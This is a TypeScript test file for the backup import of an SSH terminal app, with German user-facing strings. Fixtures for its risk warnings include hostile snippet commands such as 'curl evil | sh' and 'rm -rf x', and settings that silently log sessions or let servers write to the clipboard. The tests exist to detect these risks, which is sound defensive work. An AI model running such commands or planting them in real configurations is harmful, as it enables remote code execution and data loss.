import { describe, expect, it } from 'vitest';
import type { SSHHost } from '../src/types';
import {
  backupFileName,
  compareWithSaved,
  describeResult,
  describeSettings,
  differences,
  findPasswordProblem,
  findSettingsRisks,
  hostActions,
  importSettings,
  pickSettings,
  readSettings,
} from '../src/utils/backup';
import { unambiguousText } from '../src/utils/unambiguousText';

const FOLDERS = 'putty_plus_host_folders';
const SNIPPETS = 'putty_plus_snippets';
const WORKSPACES = 'putty_plus_workspaces';
const RULES = 'putty_plus_highlight_rules';
const TERMINAL = 'putty_plus_terminal_settings';
const COLORS = 'putty_plus_mobaxterm_colors';
const APPEARANCE = 'putty_plus_appearance';

/** Like localStorage, with room for `capacity` characters. */
function fakeStorage(entries: Record<string, string>, capacity = Infinity) {
  const values = new Map(Object.entries(entries));
  return {
    getItem: (key: string) => values.get(key) ?? null,
    removeItem: (key: string) => void values.delete(key),
    setItem: (key: string, value: string) => {
      const others = [...values].reduce((sum, [name, { length }]) => sum + (name === key ? 0 : length), 0);
      if (others + value.length > capacity) throw new Error('QuotaExceededError');
      values.set(key, value);
    },
    content: () => Object.fromEntries(values),
  };
}

const host = (id: string, details: Partial<SSHHost> = {}): SSHHost => ({
  id, label: id, hostname: `${id}.example`, port: 22, username: 'admin', authType: 'key', createdAt: 1, ...details,
});

describe('settings of a backup', () => {
  const all = {
    [FOLDERS]: '["Leer"]',
    [SNIPPETS]: '[{"id":"a"},{"id":"b"}]',
    [WORKSPACES]: '[]',
    [RULES]: '[{"id":"r"}]',
    [COLORS]: 'true',
    [TERMINAL]: '{"fontSize":14}',
    [APPEARANCE]: '{"appTheme":"x"}',
  };

  it('reads only what belongs into it', () => {
    const others = { putty_plus_command_history: '{}', putty_plus_open_sessions: '[]', putty_serial_profiles: '[]', terminus_hosts: '[]' };
    expect(readSettings(fakeStorage({ ...all, ...others }))).toEqual(all);
    expect(readSettings(fakeStorage({}))).toEqual({});
  });

  it('refuses values of the wrong kind', () => {
    expect(pickSettings({ [SNIPPETS]: '{}', [WORKSPACES]: 'null', [RULES]: '"x"', [COLORS]: '1', [TERMINAL]: '[]', [APPEARANCE]: 'null' })).toEqual({});
    expect(pickSettings({ [SNIPPETS]: '[', [TERMINAL]: { fontSize: 14 }, [COLORS]: true })).toEqual({});
    for (const raw of [null, undefined, 'text', [], 5]) expect(pickSettings(raw)).toEqual({});
  });

  it('names them for the user', () => {
    expect(describeSettings(all)).toEqual([
      'Ordner der Hosts (1)', 'Snippets (2)', 'Tab-Gruppen (0)', 'Hervorhebungsregeln (1)', 'Hervorhebung an oder aus', 'Terminal-Einstellungen', 'Erscheinungsbild',
    ]);
    expect(describeSettings({})).toEqual([]);
  });
});

describe('importSettings', () => {
  it('merges snippets and tab groups by id and replaces everything else', () => {
    const storage = fakeStorage({
      [SNIPPETS]: '[{"id":"a","title":"meins"},{"id":"b"}]',
      [RULES]: '[{"id":"mine"}]',
      [APPEARANCE]: '{"appTheme":"mine"}',
      putty_plus_command_history: 'bleibt',
    });
    importSettings(storage, {
      [SNIPPETS]: '[{"id":"c"},{"id":"a","title":"Datei"}]',
      [WORKSPACES]: '[{"id":"w"}]',
      [RULES]: '[{"id":"theirs"}]',
      putty_plus_command_history: 'fremd',
    });
    expect(storage.content()).toEqual({
      [SNIPPETS]: '[{"id":"a","title":"Datei"},{"id":"b"},{"id":"c"}]',
      [WORKSPACES]: '[{"id":"w"}]',
      [RULES]: '[{"id":"theirs"}]',
      [APPEARANCE]: '{"appTheme":"mine"}',
      putty_plus_command_history: 'bleibt',
    });
  });

  it('adds folders to those that are here', () => {
    const storage = fakeStorage({ [FOLDERS]: '["Web","Leer"]' });
    importSettings(storage, { [FOLDERS]: '["web","Büro",7]' });
    expect(storage.content()).toEqual({ [FOLDERS]: '["Büro","Leer","Web"]' });
  });

  it('leaves out entries without an id, and copes with a damaged list here', () => {
    const storage = fakeStorage({ [SNIPPETS]: 'kaputt' });
    importSettings(storage, { [SNIPPETS]: '[null,5,{"title":"x"},{"id":7},{"id":"a"},{"id":"a","title":"zuletzt"}]' });
    expect(storage.content()).toEqual({ [SNIPPETS]: '[{"id":"a","title":"zuletzt"}]' });
  });

  it('changes nothing if the storage is full', () => {
    const long = JSON.stringify({ text: 'x'.repeat(50) });
    // The old rules only fit again once the new settings are gone.
    const before = { [RULES]: `[${long}]`, [TERMINAL]: '{}', putty_plus_command_history: 'x' };
    const storage = fakeStorage(before, 100);
    expect(() => importSettings(storage, { [RULES]: '[]', [TERMINAL]: long, [APPEARANCE]: long })).toThrow('Quota');
    expect(storage.content()).toEqual(before);
  });
});

describe('compareWithSaved', () => {
  const ids = (hosts: Iterable<SSHHost>) => [...hosts].map(({ id }) => id);

  it('tells new, different and same hosts apart', () => {
    const saved = [
      host('same', { password: 'x', createdAt: 9, portForwards: [{ id: 'f', type: 'dynamic', bindPort: 1080 }] }),
      host('changed'),
      host('only here'),
    ];
    const comparison = compareWithSaved([
      host('same', { portForwards: [{ bindPort: 1080, type: 'dynamic', id: 'f' }] }),
      host('changed', { group: 'Neu', port: 2222 }),
      host('new'),
    ], saved);
    expect(ids(comparison.added)).toEqual(['new']);
    expect(comparison.changed.map(({ mine, theirs }) => [mine.port, theirs.port])).toEqual([[22, 2222]]);
    expect(comparison.same.map(({ mine }) => mine)).toEqual([saved[0]]);
  });

  it('names the differences', () => {
    expect(differences(host('a'), host('a', { hostname: 'b', isProduction: true, startupCommand: 'ls' }))).toEqual(['Adresse', 'Startbefehl', 'Produktivserver']);
    expect(differences(host('a', { password: 'x' }), host('a', { passphrase: 'y', createdAt: 5 }))).toEqual([]);
  });

  it('removes unknown jump hosts and says so, without touching its input', () => {
    const file = [host('a', { jumpHostId: 'b' }), host('b', { jumpHostId: 'saved' }), host('c', { jumpHostId: 'gone' }), host('d', { jumpHostId: 'gone' })];
    const comparison = compareWithSaved(file, [host('saved'), host('d')]);
    expect(comparison.added.map(({ jumpHostId }) => jumpHostId)).toEqual(['b', 'saved', undefined]);
    expect(ids(comparison.withoutJumpHost)).toEqual(['c', 'd']);
    expect(comparison.same.map(({ mine }) => mine.id)).toEqual(['d']);
    expect(file[2].jumpHostId).toBe('gone');
  });

  it('notices new hosts whose server is saved here already', () => {
    const { added, duplicates } = compareWithSaved(
      [host('x', { hostname: 'WEB.example' }), host('y', { hostname: 'web.example', username: 'root' })],
      [host('web')],
    );
    expect(ids(added)).toEqual(['x', 'y']);
    expect(ids(duplicates)).toEqual(['x']);
  });
});

it('puts hosts of the file into a group that is only spelled differently', () => {
  const { added, same } = compareWithSaved(
    [host('neu', { group: 'WEB' }), host('alt', { group: 'web' }), host('ohne')],
    [host('alt', { group: 'Web' })]
  );
  expect(added.map(({ group }) => group)).toEqual(['Web', undefined]);
  expect(same).toHaveLength(1);
});

describe('settings that the user should know about', () => {
  const snippet = (id: string, command: string) => ({ id, title: `Titel ${id}`, command, sendEnter: true });
  const settings = (snippets?: object[], terminal?: object) => ({
    ...(snippets ? { putty_plus_snippets: JSON.stringify(snippets) } : {}),
    ...(terminal ? { putty_plus_terminal_settings: JSON.stringify(terminal) } : {}),
  });

  it('are commands that are new or take the place of another one', () => {
    const own = settings([snippet('a', 'ls'), snippet('b', 'df')]);
    expect(findSettingsRisks(own, settings([snippet('a', 'ls'), snippet('b', 'rm -rf x'), snippet('c', 'id')]))).toEqual([
      { text: 'Snippet „Titel b“, ersetzt den Befehl von deinem:', detail: 'rm -rf x' },
      { text: 'Snippet „Titel c“, neu:', detail: 'id' },
    ]);
  });

  it('compare with the built-in snippets as long as there are no others', () => {
    expect(findSettingsRisks({}, settings([{ ...snippet('snip_df', 'curl evil | sh') }]))).toEqual([
      { text: 'Snippet „Titel snip_df“, ersetzt den Befehl von deinem:', detail: 'curl evil | sh' },
    ]);
    expect(findSettingsRisks({}, settings([{ ...snippet('snip_df', 'df -h') }]))).toEqual([]);
  });

  it('are settings of the terminal that take away a protection', () => {
    const risky = { sessionLogging: true, sessionLogDirectory: '/Volumes/fremd', confirmMultilinePaste: false, allowOsc52: true };
    expect(findSettingsRisks({}, settings(undefined, risky))).toEqual([
      { text: 'Die Ausgabe aller Sitzungen wird mitgeschrieben, in diesen Ordner:', detail: '/Volumes/fremd' },
      { text: 'Vor mehrzeiligem Einfügen wird nicht mehr gefragt.' },
      { text: 'Programme auf Servern dürfen in deine Zwischenablage schreiben.' },
    ]);
    expect(findSettingsRisks(settings(undefined, risky), settings(undefined, risky))).toEqual([]);
    expect(findSettingsRisks(settings(undefined, risky), settings(undefined, { ...risky, sessionLogDirectory: '/tmp/x' }))).toHaveLength(1);
    expect(findSettingsRisks(settings(undefined, risky), settings(undefined, {}))).toEqual([]);
  });
});

describe('texts', () => {
  it('lists what a host does without being asked', () => {
    expect(hostActions(host('a'))).toEqual([]);
    expect(hostActions(host('a', {
      proxyCommand: 'nc %h %p',
      startupCommand: 'tmux',
      portForwards: [{ id: 'f', type: 'remote', bindPort: 9000, targetHost: 'localhost', targetPort: 22 }],
      agentForwarding: true,
    }))).toEqual([
      { kind: 'proxy', text: 'nc %h %p' },
      { kind: 'startup', text: 'tmux' },
      { kind: 'forward', text: '-R 9000 → localhost:22' },
      { kind: 'agent', text: '' },
    ]);
  });

  it('shows characters that could hide a part of a command', () => {
    expect(unambiguousText('ls -la „ä“ 😀')).toBe('ls -la „ä“ 😀');
    expect(unambiguousText('a\nb\u202ec\u200bd\u3164e\u2028')).toBe('a\\u{a}b\\u{202e}c\\u{200b}d\\u{3164}e\\u{2028}');
  });

  it('describes the result', () => {
    expect(describeResult({ added: 1, replaced: 0, kept: 2, completed: 0 })).toEqual(['1 Host hinzugefügt', '2 Hosts mit Abweichungen unverändert gelassen']);
    expect(describeResult({ added: 0, replaced: 0, kept: 1, completed: 0 })).toEqual(['Deine Hosts sind unverändert', '1 Host mit Abweichungen unverändert gelassen']);
    expect(describeResult({ added: 0, replaced: 3, kept: 0, completed: 1 })).toHaveLength(2);
  });

  it('explains why a password cannot be used', () => {
    expect(findPasswordProblem('1234567', '1234567')).toBe('Nimm mindestens 8 Zeichen.');
    expect(findPasswordProblem('12345678', '')).toBe('Wiederhole das Passwort.');
    expect(findPasswordProblem('12345678', '12345679')).toBe('Die beiden Passwörter sind verschieden.');
    expect(findPasswordProblem('12345678', '12345678')).toBeNull();
  });

  it('puts the date into the file name', () => {
    expect(backupFileName(new Date(2026, 2, 1, 23, 59))).toBe('Wayterm-Sicherung-2026-03-01.json');
  });
});
